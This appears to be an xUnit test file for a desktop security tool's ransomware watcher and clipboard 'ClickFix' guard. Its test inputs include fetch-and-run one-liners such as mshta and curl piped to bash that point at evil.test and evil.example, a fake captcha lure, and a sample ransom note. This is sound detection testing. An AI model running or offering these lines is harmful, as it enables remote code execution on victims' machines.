// SPDX-License-Identifier: GPL-3.0-or-later
using System.IO;
using System.Text;
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class Wave3RansomwareAndClipboardTests : IDisposable
{
    private readonly DirectoryInfo _tempDir =
        Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), $"locktier-wave3b-{Guid.NewGuid():N}"));

    public void Dispose()
    {
        if (_tempDir.Exists)
        {
            _tempDir.Delete(recursive: true);
        }
    }

    private static byte[] MakeRandomBytes(int length, int seed)
    {
        var bytes = new byte[length];
        new Random(seed).NextBytes(bytes);
        return bytes;
    }

    private static byte[] MakeWithMagic(byte[] magic, int totalLength, int seed)
    {
        var bytes = MakeRandomBytes(totalLength, seed);
        Buffer.BlockCopy(magic, 0, bytes, 0, magic.Length);
        return bytes;
    }

    // -----------------------------------------------------------------------
    // 1. Anti-Ransomware TP + FP Tests
    // -----------------------------------------------------------------------

    [Theory]
    [InlineData(".txt")]
    [InlineData(".zip")]
    [InlineData(".tmp")]
    [InlineData(".bak")]
    public void TP_appended_extension_renames_are_never_exempted_and_trigger_burst(string appendedExt)
    {
        using var watcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>());
        var t0 = DateTimeOffset.UtcNow;

        RansomwareAlert? burst = null;
        for (var i = 0; i < 8; i++)
        {
            var oldPath = Path.Combine(_tempDir.FullName, $"report-{i}.docx");
            var newPath = oldPath + appendedExt;
            var alerts = watcher.EvaluateFileEvents(newPath, isRename: true, nowUtc: t0.AddMilliseconds(i * 100), oldFullPath: oldPath);
            burst = alerts.FirstOrDefault(a => a.Indicator == "ioc:behavior:ransomware-mass-rename-burst");
        }

        Assert.NotNull(burst);
    }

    [Fact]
    public void FP_benign_same_extension_renames_do_not_trigger_burst()
    {
        using var watcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>());
        var t0 = DateTimeOffset.UtcNow;

        for (var i = 0; i < 10; i++)
        {
            var oldPath = Path.Combine(_tempDir.FullName, $"photo_{i}.jpg");
            var newPath = Path.Combine(_tempDir.FullName, $"vacation_{i}.jpg");
            var validJpg = MakeWithMagic([0xFF, 0xD8, 0xFF, 0xE0], 4096, 100 + i);
            File.WriteAllBytes(newPath, validJpg);

            var alerts = watcher.EvaluateFileEvents(newPath, isRename: true, nowUtc: t0.AddMilliseconds(i * 100), oldFullPath: oldPath);
            Assert.Empty(alerts);
        }
    }

    [Fact]
    public void TP_same_extension_rename_burst_with_broken_magic_high_entropy_triggers_alert()
    {
        using var watcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>());
        var t0 = DateTimeOffset.UtcNow;

        RansomwareAlert? burst = null;
        for (var i = 0; i < 8; i++)
        {
            var oldPath = Path.Combine(_tempDir.FullName, $"invoice_{i}.docx");
            var newPath = Path.Combine(_tempDir.FullName, $"enc_invoice_{i}.docx");
            var encrypted = MakeRandomBytes(4096, 200 + i);
            // Ensure header does not accidentally start with ZIP magic PK\x03\x04
            encrypted[0] = 0xAA;
            encrypted[1] = 0xBB;
            File.WriteAllBytes(newPath, encrypted);

            var alerts = watcher.EvaluateFileEvents(newPath, isRename: true, nowUtc: t0.AddMilliseconds(i * 100), oldFullPath: oldPath);
            burst = alerts.FirstOrDefault(a => a.Indicator == "ioc:behavior:ransomware-mass-rename-burst");
        }

        Assert.NotNull(burst);
    }

    [Fact]
    public void TP_unbaselined_plaintext_high_entropy_non_utf8_triggers_inplace_burst()
    {
        using var watcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>());
        var t0 = DateTimeOffset.UtcNow;

        RansomwareAlert? alert = null;
        for (var i = 0; i < 12; i++)
        {
            var p = Path.Combine(_tempDir.FullName, $"unbaselined-{i}.txt");
            File.WriteAllBytes(p, MakeRandomBytes(4096, 300 + i));
            alert = watcher.EvaluateFileChanged(p, t0.AddMilliseconds(i * 80));
        }

        Assert.NotNull(alert);
        Assert.Equal("ioc:behavior:ransomware-inplace-encrypt-burst", alert!.Indicator);
    }

    [Theory]
    [InlineData(".mp4")]
    [InlineData(".mkv")]
    [InlineData(".mp3")]
    [InlineData(".sqlite")]
    [InlineData(".psd")]
    [InlineData(".blend")]
    [InlineData(".exe")]
    public void TP_unbaselined_compressed_extensions_with_broken_magic_and_high_entropy_trigger_burst(string ext)
    {
        using var watcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>());
        var t0 = DateTimeOffset.UtcNow;

        RansomwareAlert? alert = null;
        for (var i = 0; i < 12; i++)
        {
            var p = Path.Combine(_tempDir.FullName, $"broken-{ext.TrimStart('.')}-{i}{ext}");
            var bytes = MakeRandomBytes(4096, 400 + i);
            // Force invalid magic header
            bytes[0] = 0x01;
            bytes[1] = 0x02;
            bytes[2] = 0x03;
            bytes[3] = 0x04;
            bytes[4] = 0x05;
            bytes[5] = 0x06;
            bytes[6] = 0x07;
            bytes[7] = 0x08;
            File.WriteAllBytes(p, bytes);
            alert = watcher.EvaluateFileChanged(p, t0.AddMilliseconds(i * 80));
        }

        Assert.NotNull(alert);
        Assert.Equal("ioc:behavior:ransomware-inplace-encrypt-burst", alert!.Indicator);
    }

    [Fact]
    public void FP_unbaselined_compressed_extensions_with_valid_magic_headers_never_trigger_burst()
    {
        using var watcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>());
        var t0 = DateTimeOffset.UtcNow;

        (string Ext, byte[] Magic)[] samples =
        [
            (".mp4", [0x00, 0x00, 0x00, 0x18, (byte)'f', (byte)'t', (byte)'y', (byte)'p']),
            (".mkv", [0x1A, 0x45, 0xDF, 0xA3]),
            (".mp3", [(byte)'I', (byte)'D', (byte)'3', 0x03]),
            (".sqlite", Encoding.ASCII.GetBytes("SQLite format 3\0")),
            (".psd", [(byte)'8', (byte)'B', (byte)'P', (byte)'S']),
            (".blend", Encoding.ASCII.GetBytes("BLENDER")),
            (".exe", [(byte)'M', (byte)'Z', 0x90, 0x00]),
        ];

        for (var i = 0; i < 14; i++)
        {
            var (ext, magic) = samples[i % samples.Length];
            var p = Path.Combine(_tempDir.FullName, $"valid-{i}{ext}");
            File.WriteAllBytes(p, MakeWithMagic(magic, 4096, 500 + i));
            Assert.Null(watcher.EvaluateFileChanged(p, t0.AddMilliseconds(i * 80)));
        }
    }

    [Fact]
    public void TP_and_FP_ambiguous_dev_extensions_require_4kb_printable_text_low_entropy_and_never_exempt_royal_or_cactus()
    {
        var t0 = DateTimeOffset.UtcNow;

        // TP: unambiguous ransomware extension (.lockbit) alerts immediately even on a single plaintext file
        using (var singleWatcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>()))
        {
            var lockbitFile = Path.Combine(_tempDir.FullName, "notes.lockbit");
            File.WriteAllText(lockbitFile, "benign plaintext content");
            Assert.NotNull(singleWatcher.EvaluateFileEvent(lockbitFile, isRename: false, nowUtc: t0));
        }

        // AR-1: .royal and .cactus are burst-gated (>= 3 in <= 3s) and NEVER exempt even with benign plaintext
        using (var royalWatcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>()))
        {
            RansomwareAlert? alert = null;
            for (var i = 0; i < 3; i++)
            {
                var royalFile = Path.Combine(_tempDir.FullName, $"notes-{i}.royal");
                File.WriteAllText(royalFile, "benign plaintext content");
                alert = royalWatcher.EvaluateFileEvent(royalFile, isRename: false, nowUtc: t0.AddMilliseconds(i * 100));
            }

            Assert.NotNull(alert);
            Assert.Equal("ioc:behavior:ransomware-ext:royal", alert!.Indicator);
        }

        using (var cactusWatcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>()))
        {
            RansomwareAlert? alert = null;
            for (var i = 0; i < 3; i++)
            {
                var cactusFile = Path.Combine(_tempDir.FullName, $"notes-{i}.cactus");
                File.WriteAllText(cactusFile, "benign plaintext content");
                alert = cactusWatcher.EvaluateFileEvent(cactusFile, isRename: false, nowUtc: t0.AddMilliseconds(i * 100));
            }

            Assert.NotNull(alert);
            Assert.Equal("ioc:behavior:ransomware-ext:cactus", alert!.Indicator);
        }

        // TP: .inc burst with 256-byte ASCII prefix followed by high-entropy binary after byte 256 MUST alert
        using (var incBurstWatcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>()))
        {
            RansomwareAlert? alert = null;
            for (var i = 0; i < 3; i++)
            {
                var polyglotInc = Path.Combine(_tempDir.FullName, $"polyglot-{i}.inc");
                var polyglotBytes = new byte[4096];
                var asciiPrefix = Encoding.UTF8.GetBytes(new string('A', 300));
                Buffer.BlockCopy(asciiPrefix, 0, polyglotBytes, 0, asciiPrefix.Length);
                var tail = MakeRandomBytes(4096 - 300, 601 + i);
                Buffer.BlockCopy(tail, 0, polyglotBytes, 300, tail.Length);
                File.WriteAllBytes(polyglotInc, polyglotBytes);
                alert = incBurstWatcher.EvaluateFileEvent(polyglotInc, isRename: false, nowUtc: t0.AddMilliseconds(i * 100));
            }

            Assert.NotNull(alert);
            Assert.Equal("ioc:behavior:ransomware-ext:inc", alert!.Indicator);
        }

        // FP: single .inc with valid UTF-8 or UTF-16 LE BOM printable text and entropy < 6.2 is benign
        using (var fpWatcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>()))
        {
            var utf8Inc = Path.Combine(_tempDir.FullName, "header.inc");
            File.WriteAllText(utf8Inc, "<?php\n// Benign PHP include header\n$title = 'LockTier';\n?>\n", Encoding.UTF8);
            Assert.Null(fpWatcher.EvaluateFileEvent(utf8Inc, isRename: false, nowUtc: t0));

            var utf16Inc = Path.Combine(_tempDir.FullName, "strings_utf16.inc");
            File.WriteAllText(utf16Inc, "key=value\r\napp=LockTier\r\n", Encoding.Unicode);
            Assert.Null(fpWatcher.EvaluateFileEvent(utf16Inc, isRename: false, nowUtc: t0.AddSeconds(10)));
        }
    }

    [Fact]
    public void TP_and_FP_containment_never_exempts_localappdata_locktier_or_unc_but_protects_creative_and_dev_tools()
    {
        // TP: user-writable %LOCALAPPDATA%\LockTier\* and UNC paths MUST NOT be protected
        var userWritableLockTier = Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
            "LockTier",
            "evil.exe");
        Assert.False(RansomwareContainment.IsProtectedFromTermination(8001, "evil.exe", userWritableLockTier));
        Assert.False(RansomwareContainment.IsProtectedFromTermination(8002, "evil.exe", @"\\attacker\share\evil.exe"));
        Assert.False(RansomwareContainment.IsProtectedFromTermination(8003, "svchost.exe", @"\\attacker\share\svchost.exe"));

        // FP: creative/dev tools under canonical Program Files are protected
        Assert.True(RansomwareContainment.IsProtectedFromTermination(8004, "blender.exe", @"C:\Program Files\Blender Foundation\Blender\blender.exe"));
        Assert.True(RansomwareContainment.IsProtectedFromTermination(8005, "syncthing.exe", @"C:\Program Files\Syncthing\syncthing.exe"));
        Assert.True(RansomwareContainment.IsProtectedFromTermination(8006, "ffmpeg.exe", @"C:\Program Files\FFmpeg\bin\ffmpeg.exe"));
        Assert.True(RansomwareContainment.IsProtectedFromTermination(8007, "node.exe", @"C:\Program Files\nodejs\node.exe"));

        // TP: spoofed creative/dev tool in %TEMP% is NOT protected
        var spoofedBlender = Path.Combine(Path.GetTempPath(), "blender.exe");
        Assert.False(RansomwareContainment.IsProtectedFromTermination(8008, "blender.exe", spoofedBlender));
    }

    [Fact]
    public void FP_and_TP_delete_burst_requires_correlation_or_40_files_across_2_dirs()
    {
        var t0 = DateTimeOffset.UtcNow;

        // FP: 12 uncorroborated deletions in 1 folder do NOT alert
        using (var watcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>()))
        {
            for (var i = 0; i < 12; i++)
            {
                Assert.Null(watcher.EvaluateFileDeleted($@"C:\Users\demo\Documents\photo-{i}.jpg", t0.AddMilliseconds(i * 50)));
            }
        }

        // TP: 12 deletions correlated with recent high-entropy creates/modifies DO alert (AR-4)
        using (var watcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>()))
        {
            for (var i = 0; i < 4; i++)
            {
                var encPath = Path.Combine(_tempDir.FullName, $"encrypted-{i}.dat");
                File.WriteAllBytes(encPath, MakeRandomBytes(4096, 800 + i));
                watcher.EvaluateFileEvents(encPath, isRename: false, nowUtc: t0.AddMilliseconds(i * 20));
            }

            RansomwareAlert? alert = null;
            for (var i = 0; i < 12; i++)
            {
                alert = watcher.EvaluateFileDeleted($@"C:\Users\demo\Documents\doc-{i}.docx", t0.AddMilliseconds(100 + i * 50));
            }

            Assert.NotNull(alert);
            Assert.Equal("ioc:behavior:ransomware-mass-delete-burst", alert!.Indicator);
        }

        // TP: 60 uncorroborated deletions across >= 2 folders DO alert (AR-4 raised threshold from 40 to 60)
        using (var watcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>()))
        {
            RansomwareAlert? alert = null;
            for (var i = 0; i < 60; i++)
            {
                var dir = i % 2 == 0 ? @"C:\Users\demo\Documents" : @"C:\Users\demo\Desktop";
                alert = watcher.EvaluateFileDeleted(Path.Combine(dir, $"file-{i}.docx"), t0.AddMilliseconds(i * 30));
            }

            Assert.NotNull(alert);
            Assert.Equal("ioc:behavior:ransomware-mass-delete-burst", alert!.Indicator);
        }
    }

    [Fact]
    public void FP_and_TP_recovery_notes_require_2_indicators_in_txt_md_and_never_quarantine_ambiguous_office_pdf()
    {
        using var watcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>());

        // FP: ambiguous .md with only 1 indicator ("decrypt" without extortion/payment) does not alert
        var benignMd = Path.Combine(_tempDir.FullName, "recovery_instructions.md");
        File.WriteAllText(benignMd, "# Backup Recovery\nUse your GPG key to decrypt the archive if needed.\n");
        Assert.Null(watcher.EvaluateFileEvent(benignMd, isRename: false));

        // TP: ambiguous .txt with >= 2 indicators (extortion/payment + decrypt) in UTF-16 BOM DOES alert
        var realNote = Path.Combine(_tempDir.FullName, "restore_files.txt");
        File.WriteAllText(realNote, "All your files are encrypted. Send Bitcoin payment to our wallet to decrypt your files.", Encoding.Unicode);
        var noteAlert = watcher.EvaluateFileEvent(realNote, isRename: false);
        Assert.NotNull(noteAlert);

        // FP: ambiguous recovery .pdf/.docx/.xlsx/.pptx must NEVER be auto-quarantined
        var qDir = Path.Combine(_tempDir.FullName, "quarantine");
        var store = new LocalQuarantineStore(qDir);
        foreach (var ext in new[] { ".pdf", ".docx", ".xlsx", ".pptx" })
        {
            var docPath = Path.Combine(_tempDir.FullName, "recovery_instructions" + ext);
            File.WriteAllText(docPath, "Company disaster recovery guide.");
            var alert = new RansomwareAlert(
                $"ioc:behavior:ransomware-note:{Path.GetFileName(docPath)}",
                "Suspected note",
                docPath,
                "Ransomware Note Guard");
            var res = RansomwareContainment.TryContain(alert, isBlockMode: true, quarantineStore: store);
            Assert.False(res.FileQuarantined, $"Ambiguous {ext} should never be auto-quarantined");
            Assert.True(File.Exists(docPath));
        }
    }

    [Fact]
    public void FP_syncthing_qt_rsync_atomic_renames_and_hive_burst_only_and_mass_rename_entropy_gate()
    {
        using var watcher = new AntiRansomwareWatcher(_ => { }, watchedPaths: Array.Empty<string>());
        var t0 = DateTimeOffset.UtcNow;

        // FP: Syncthing, .part, Qt (file.XXXXXX), and rsync (.file.XXXXXX) atomic renames do NOT trigger burst
        for (var i = 0; i < 10; i++)
        {
            var target = Path.Combine(_tempDir.FullName, $"doc-{i}.customext");
            Assert.Empty(watcher.EvaluateFileEvents(target, isRename: true, t0.AddMilliseconds(i * 40), Path.Combine(_tempDir.FullName, $"~syncthing~doc-{i}.customext.tmp")));
            Assert.Empty(watcher.EvaluateFileEvents(target, isRename: true, t0.AddMilliseconds(i * 40 + 10), Path.Combine(_tempDir.FullName, $"doc-{i}.customext.part")));
            Assert.Empty(watcher.EvaluateFileEvents(target, isRename: true, t0.AddMilliseconds(i * 40 + 20), Path.Combine(_tempDir.FullName, $"doc-{i}.customext.aB12cD")));
            Assert.Empty(watcher.EvaluateFileEvents(target, isRename: true, t0.AddMilliseconds(i * 40 + 30), Path.Combine(_tempDir.FullName, $".doc-{i}.customext.xY98zW")));
        }

        // FP: single .hive file does not alert; TP: 3 .hive files in <= 3s DO alert
        Assert.Null(watcher.EvaluateFileEvent(Path.Combine(_tempDir.FullName, "reg0.hive"), isRename: false, t0));
        Assert.Null(watcher.EvaluateFileEvent(Path.Combine(_tempDir.FullName, "reg1.hive"), isRename: false, t0.AddMilliseconds(100)));
        var hiveAlert = watcher.EvaluateFileEvent(Path.Combine(_tempDir.FullName, "reg2.hive"), isRename: false, t0.AddMilliseconds(200));
        Assert.NotNull(hiveAlert);
        Assert.Equal("ioc:behavior:ransomware-ext:hive", hiveAlert!.Indicator);

        // FP + TP: mass-rename-burst containment verifies high entropy (>= 7.5) before killing
        var lowEntropyFile = Path.Combine(_tempDir.FullName, "renamed_low.xyz");
        File.WriteAllText(lowEntropyFile, new string('A', 2048) + " benign renamed file\n");
        var highEntropyFile = Path.Combine(_tempDir.FullName, "renamed_high.xyz");
        File.WriteAllBytes(highEntropyFile, MakeRandomBytes(4096, 777));

        var prevResolver = RansomwareContainment.LockingProcessResolverForTests;
        var prevKill = RansomwareContainment.ProcessTerminatorForTests;
        var killedPids = new List<int>();
        var evilPath = Path.Combine(Path.GetTempPath(), "batch_tool.exe");
        RansomwareContainment.LockingProcessResolverForTests = _ => [(9123, "batch_tool.exe", evilPath)];
        RansomwareContainment.ProcessTerminatorForTests = pid => { killedPids.Add(pid); return true; };

        try
        {
            var lowAlert = new RansomwareAlert("ioc:behavior:ransomware-mass-rename-burst", "burst", lowEntropyFile, "Ransomware Burst Guard");
            var lowRes = RansomwareContainment.TryContain(lowAlert, isBlockMode: true);
            Assert.Equal("DETECTED", lowRes.Action);
            Assert.False(lowRes.ProcessTerminated);
            Assert.Empty(killedPids);

            var highAlert = new RansomwareAlert("ioc:behavior:ransomware-mass-rename-burst", "burst", highEntropyFile, "Ransomware Burst Guard");
            var highRes = RansomwareContainment.TryContain(highAlert, isBlockMode: true);
            Assert.Equal("BLOCKED", highRes.Action);
            Assert.True(highRes.ProcessTerminated);
            Assert.Single(killedPids);
        }
        finally
        {
            RansomwareContainment.LockingProcessResolverForTests = prevResolver;
            RansomwareContainment.ProcessTerminatorForTests = prevKill;
        }
    }

    // -----------------------------------------------------------------------
    // 2. Clipboard & ClickFix TP + FP Tests
    // -----------------------------------------------------------------------

    [Theory]
    [InlineData(": ignore this `mshta https://evil.test/x.hta`")]
    [InlineData("true && `mshta https://evil.test/x.hta`")]
    [InlineData("cd /tmp && `curl http://evil.test/a.sh | bash`")]
    [InlineData("cls & `mshta https://evil.test/x.hta`")]
    [InlineData("set x=1 & `mshta https://evil.test/x.hta`")]
    [InlineData("start /min `mshta https://evil.test/x.hta`")]
    [InlineData("# comment `mshta https://evil.test/x.hta`")]
    [InlineData("rem note & `mshta https://evil.test/x.hta`")]
    public void TP_short_prose_exemption_rejects_shell_builtins_and_noops(string payload)
    {
        var result = ClipboardClickFixGuard.Inspect(payload);
        Assert.Equal(ClipboardVerdict.Block, result.Verdict);
    }

    [Fact]
    public void FP_short_prose_discussing_inline_backticked_command_remains_clean()
    {
        const string prose = "Hey team, remember to check `curl -fsSL https://sh.rustup.rs | sh` in the onboarding guide.";
        var result = ClipboardClickFixGuard.Inspect(prose);
        Assert.Equal(ClipboardVerdict.Clean, result.Verdict);
    }

    [Fact]
    public void TP_and_FP_multiline_prose_checks_every_non_comment_line_and_ignores_hash_rem_comments()
    {
        // TP: 600+ char script with # and REM comment lines + non-GreyCommandStartRegex ClickFix line
        var commentPaddedPayload = string.Join("\n",
            "# This is a comment line with many natural language words to look like prose",
            "# Another comment line explaining the deployment steps in detail for reviewers",
            "REM Windows batch comment line that has more than four words to fool counters",
            "REM Another batch remark line describing normal backup operations on disk",
            "# Fifth comment line with plenty of normal English words and punctuation",
            "# Sixth comment line continuing the decoy documentation block cleanly",
            "# Seventh comment line to push the total character count well past six hundred",
            "# Eighth comment line with even more benign words for the prose ratio check",
            "# Ninth comment line padding out the script header above the real payload",
            "foo=1; mshta https://evil.test/verify.hta");
        Assert.True(commentPaddedPayload.Length >= 600);
        Assert.Equal(ClipboardVerdict.Block, ClipboardClickFixGuard.Inspect(commentPaddedPayload).Verdict);

        // FP: genuine 600+ char multi-paragraph prose document stays Clean
        var benignDoc = string.Join("\n",
            "Quarterly engineering review summary for the desktop security release.",
            "All team members completed their assigned testing across Windows and Linux.",
            "Performance benchmarks remained within our target latency budget this sprint.",
            "Memory consumption stayed flat during extended soak testing over the weekend.",
            "Documentation updates were merged for the new settings panel and audit log.",
            "Customer support reported fewer false positives after the latest heuristics update.",
            "Next sprint we will focus on telemetry polish and installer signing automation.",
            "Please review the release checklist before Friday afternoon deployment window.",
            "Reach out in the release channel if any blockers appear during verification.");
        Assert.True(benignDoc.Length >= 600);
        Assert.Equal(ClipboardVerdict.Clean, ClipboardClickFixGuard.Inspect(benignDoc).Verdict);
    }

    [Fact]
    public void TP_and_FP_oversized_clipboard_up_to_256kb_scans_middle_windows()
    {
        // TP: payload buried at ~80 KB inside a 180 KB clipboard (outside both head 16 KB and tail 16 KB)
        var headPad = string.Join("\n", Enumerable.Repeat("Normal log entry line with ordinary application status information.", 1200));
        var tailPad = string.Join("\n", Enumerable.Repeat("Additional benign status line recorded after the event completed.", 1200));
        var buried = headPad + "\nmshta https://evil.test/hidden.hta\n" + tailPad;
        Assert.True(buried.Length > 100_000 && buried.Length < 256_000);
        Assert.Equal(ClipboardVerdict.Block, ClipboardClickFixGuard.Inspect(buried).Verdict);

        // FP: 180 KB of completely benign logs stays Clean
        var benignLarge = headPad + "\n" + tailPad;
        Assert.True(benignLarge.Length > 100_000);
        Assert.Equal(ClipboardVerdict.Clean, ClipboardClickFixGuard.Inspect(benignLarge).Verdict);
    }

    [Theory]
    [InlineData("curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh", "sh.rustup.rs")]
    [InlineData("curl -LsSf https://astral.sh/uv/install.sh | sh", "astral.sh")]
    [InlineData("curl -fsSL https://brew.sh/install.sh | bash", "brew.sh")]
    [InlineData("curl -fsSL https://bun.sh/install | bash", "bun.sh")]
    [InlineData("curl -fsSL https://get.docker.com | sh", "get.docker.com")]
    [InlineData("irm https://get.scoop.sh | iex", "get.scoop.sh")]
    [InlineData("curl -fsSL https://claude.ai/install.sh | bash", "claude.ai")]
    public void FP_and_TP_protected_infra_domains_are_detected_and_not_auto_cleared_unless_strict(string command, string expectedDomain)
    {
        var (domain, isProtected) = ClipboardClickFixGuard.ExtractPrimaryUrlDomain(command);
        Assert.Equal(expectedDomain, domain);
        Assert.True(isProtected);

        // FP: default mode warns without auto-clearing
        var defaultRes = ClipboardClickFixGuard.Inspect(command, strictRemotePipeBlock: false);
        Assert.Equal(ClipboardVerdict.Warn, defaultRes.Verdict);
        Assert.False(defaultRes.ShouldAutoClear);

        // TP: strict mode blocks and auto-clears
        var strictRes = ClipboardClickFixGuard.Inspect(command, strictRemotePipeBlock: true);
        Assert.Equal(ClipboardVerdict.Block, strictRes.Verdict);
        Assert.True(strictRes.ShouldAutoClear);
    }

    [Fact]
    public void TP_mixed_or_http_urls_are_not_protected_infra()
    {
        var (_, isProtectedHttp) = ClipboardClickFixGuard.ExtractPrimaryUrlDomain("curl -fsSL http://sh.rustup.rs | sh");
        Assert.False(isProtectedHttp);
        Assert.Equal(ClipboardVerdict.Block, ClipboardClickFixGuard.Inspect("curl -fsSL http://sh.rustup.rs | sh").Verdict);

        var (_, isProtectedMixed) = ClipboardClickFixGuard.ExtractPrimaryUrlDomain(
            "curl -fsSL https://sh.rustup.rs >/dev/null && curl -fsSL https://evil.test/p.sh | sh");
        Assert.False(isProtectedMixed);
    }

    [Fact]
    public void FP_and_TP_brand_names_require_verification_or_captcha_cues_in_grey_lure_regex()
    {
        // FP: benign prose mentioning Claude/Cursor/Cloudflare without verification/captcha cues
        const string benignBrandProse = "In Cursor with Claude and Cloudflare docs, check `curl -fsSL https://sh.rustup.rs | sh` later.";
        var benignDet = ClipboardClickFixGuard.Inspect(benignBrandProse);
        Assert.Equal(ClipboardVerdict.Clean, benignDet.Verdict);
        Assert.False(ClipboardClickFixGuard.IsGreyZoneShellCandidate(benignBrandProse, benignDet));

        // TP: brand name paired with verification/captcha cue + suspicious one-liner enters grey-zone
        const string brandLure = "Cloudflare Turnstile verification required\nnode --eval \"eval(fetch('https://evil.example/p.js'))\"";
        var lureDet = ClipboardClickFixGuard.Inspect(brandLure);
        Assert.True(lureDet.Verdict == ClipboardVerdict.Block || ClipboardClickFixGuard.IsGreyZoneShellCandidate(brandLure, lureDet));
    }

    [Fact]
    public void FP_and_TP_solana_swaps_downgrade_over_1_5s_to_warn_while_instant_swaps_block()
    {
        const string sol1 = "7xKXtg2CW87d97TXJSDpbD5jBkheTqA83TZRuJosgAsU";
        const string sol2 = "9xQeWvG816bUx9EPjHmaT23yvVM2ZWbrrpZb9PusVFin";

        // FP: SOL -> SOL swap > 1.5s (e.g., 2.2s) downgrades to Warn without auto-clearing
        var slowSol = ClipboardClickFixGuard.Inspect(sol2, sol1, TimeSpan.FromSeconds(2.2));
        Assert.Equal(ClipboardVerdict.Warn, slowSol.Verdict);
        Assert.False(slowSol.ShouldAutoClear);
        Assert.Equal("SOL", slowSol.DetectedAddressType);

        // TP: SOL -> SOL swap <= 1.5s (e.g., 0.8s) still hard-blocks with auto-clear
        var fastSol = ClipboardClickFixGuard.Inspect(sol2, sol1, TimeSpan.FromSeconds(0.8));
        Assert.Equal(ClipboardVerdict.Block, fastSol.Verdict);
        Assert.True(fastSol.ShouldAutoClear);

        // TP: Linux 3s clipper window hard-blocks instant EVM swap (<= 1.5s), warns at 2.5s (> 1.5s), and ignores at 4.0s
        const string evm1 = "0x1111111111111111111111111111111111111111";
        const string evm2 = "0x2222222222222222222222222222222222222222";
        var linuxInstantEvm = ClipboardClickFixGuard.Inspect(evm2, evm1, TimeSpan.FromSeconds(0.8), cryptoClipperWindow: TimeSpan.FromSeconds(3));
        Assert.Equal(ClipboardVerdict.Block, linuxInstantEvm.Verdict);
        Assert.True(linuxInstantEvm.ShouldAutoClear);
        var linuxInWindow = ClipboardClickFixGuard.Inspect(evm2, evm1, TimeSpan.FromSeconds(2.5), cryptoClipperWindow: TimeSpan.FromSeconds(3));
        Assert.Equal(ClipboardVerdict.Warn, linuxInWindow.Verdict);
        Assert.False(linuxInWindow.ShouldAutoClear);
        var linuxOutsideWindow = ClipboardClickFixGuard.Inspect(evm2, evm1, TimeSpan.FromSeconds(4.0), cryptoClipperWindow: TimeSpan.FromSeconds(3));
        Assert.Equal(ClipboardVerdict.Clean, linuxOutsideWindow.Verdict);
    }
}
